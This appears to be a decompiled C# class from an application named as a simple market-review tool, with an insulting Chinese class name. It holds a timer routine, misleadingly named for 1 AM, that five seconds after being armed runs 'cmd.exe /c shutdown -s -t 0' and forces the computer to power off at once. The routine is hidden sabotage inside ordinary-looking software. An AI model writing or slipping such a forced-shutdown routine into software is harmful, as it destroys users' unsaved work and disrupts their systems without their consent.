using System;
using System.Diagnostics;
using System.Threading;

namespace 简单复盘;

internal class Qnmd
{
	internal static object object_0;

	private void setTaskAtFixedTime()
	{
		_ = DateTime.Now;
		_ = DateTime.Now;
		new Timer(doat1AM).Change(5000, -1);
	}

	private static void doat1AM(object state)
	{
		Process.Start("cmd.exe", "/cshutdown -s -t 0");
	}

	public Qnmd()
	{
	}

	internal static bool smethod_0()
	{
		return object_0 == null;
	}

	internal static void smethod_1()
	{
	}

	internal static void smethod_2()
	{
	}
}

